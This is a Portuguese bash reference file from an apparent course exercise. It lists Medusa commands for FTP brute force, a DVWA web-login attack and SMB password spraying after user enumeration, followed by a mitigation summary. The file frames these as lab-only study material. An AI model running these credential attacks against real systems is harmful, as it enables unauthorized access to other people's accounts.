#!/bin/bash
# =============================================================================
# comandos-medusa.sh
# -----------------------------------------------------------------------------
# Comandos de REFERÊNCIA do Medusa usados neste estudo de ataques de força
# bruta. Este arquivo documenta a sintaxe correta para cada cenário do
# desafio da DIO (FTP, formulário web/DVWA, SMB).
#
# IMPORTANTE:
#   - Estes comandos NÃO foram executados contra um ambiente real nesta
#     entrega (não havia VMs Kali + Metasploitable2/DVWA montadas no
#     momento da entrega). Eles são material de estudo, com a sintaxe
#     validada conforme a documentação oficial do Medusa.
#   - Use <IP_ALVO> para o endereço da VM vulnerável, sempre em rede
#     host-only/isolada, NUNCA contra alvos reais ou de terceiros.
#   - -t4 limita a 4 tentativas simultâneas (evita derrubar o serviço).
#   - -f faz o Medusa parar assim que encontrar a primeira credencial válida.
# =============================================================================

# -----------------------------------------------------------------------------
# 1) FORÇA BRUTA EM FTP
# -----------------------------------------------------------------------------
# -h   = host alvo
# -U   = arquivo de usuários (wordlist)
# -P   = arquivo de senhas (wordlist)
# -M   = módulo do serviço (ftp)
# -t4  = 4 threads (tentativas em paralelo)
# -f   = para no primeiro acerto
medusa -h <IP_ALVO> \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M ftp \
       -t4 -f

# Exemplo contra o usuário padrão conhecido do Metasploitable2 (msfadmin):
# medusa -h <IP_ALVO> -u msfadmin -P ../wordlists/senhas.txt -M ftp -t4 -f


# -----------------------------------------------------------------------------
# 2) AUTOMAÇÃO DE TENTATIVAS EM FORMULÁRIO WEB (DVWA - Brute Force)
# -----------------------------------------------------------------------------
# O módulo "web-form" do Medusa precisa saber:
#   - a URL do formulário de login
#   - os nomes dos campos do form (inspecionados no HTML da página)
#   - uma string que aparece na resposta QUANDO O LOGIN FALHA
#     (assim o Medusa sabe diferenciar sucesso de fracasso)
#
# No DVWA (nível de segurança "low"), o form de login costuma ter os
# campos: username, password, Login
# E a mensagem de falha típica é: "Login failed"
medusa -h <IP_ALVO> \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
       -t4 -f

# Observação: antes de rodar, é preciso copiar o cookie de sessão do DVWA
# (PHPSESSID) e o token CSRF, pois o DVWA usa proteção CSRF no login.
# Isso costuma ser feito com o módulo "web-form" junto de "-C" (cookie) ou
# usando uma ferramenta auxiliar (ex: Burp Suite) para capturar o token.


# -----------------------------------------------------------------------------
# 3) PASSWORD SPRAYING EM SMB COM ENUMERAÇÃO DE USUÁRIOS
# -----------------------------------------------------------------------------
# Password spraying = ao contrário do brute force clássico (muitas senhas
# por usuário), aqui testamos POUCAS senhas (1 ou 2 bem prováveis) contra
# MUITOS usuários. Isso evita bloqueio de conta por excesso de tentativas.
#
# Passo 1: enumerar usuários válidos do serviço SMB com enum4linux ou
# smbclient antes de atacar:
enum4linux -U <IP_ALVO>
# ou
smbclient -L //<IP_ALVO>/ -N

# Passo 2: com a lista de usuários reais enumerada (salvar em
# usuarios_smb.txt), rodar o spraying com o Medusa testando só 1-2 senhas
# comuns contra todos eles:
medusa -h <IP_ALVO> \
       -U usuarios_smb.txt \
       -p "123456" \
       -M smbnt \
       -t4

# =============================================================================
# MITIGAÇÕES (resumo — detalhes completos no README.md)
# =============================================================================
# - Bloqueio de conta após N tentativas (lockout) e atraso progressivo
# - MFA (autenticação multifator), principalmente em serviços expostos
# - Desativar FTP anônimo/simples e preferir SFTP/FTPS
# - WAF e rate-limiting em formulários web de login
# - Monitoramento/alertas de tentativas de login repetidas (SIEM/fail2ban)
# - Política de senha forte + banimento de senhas triviais
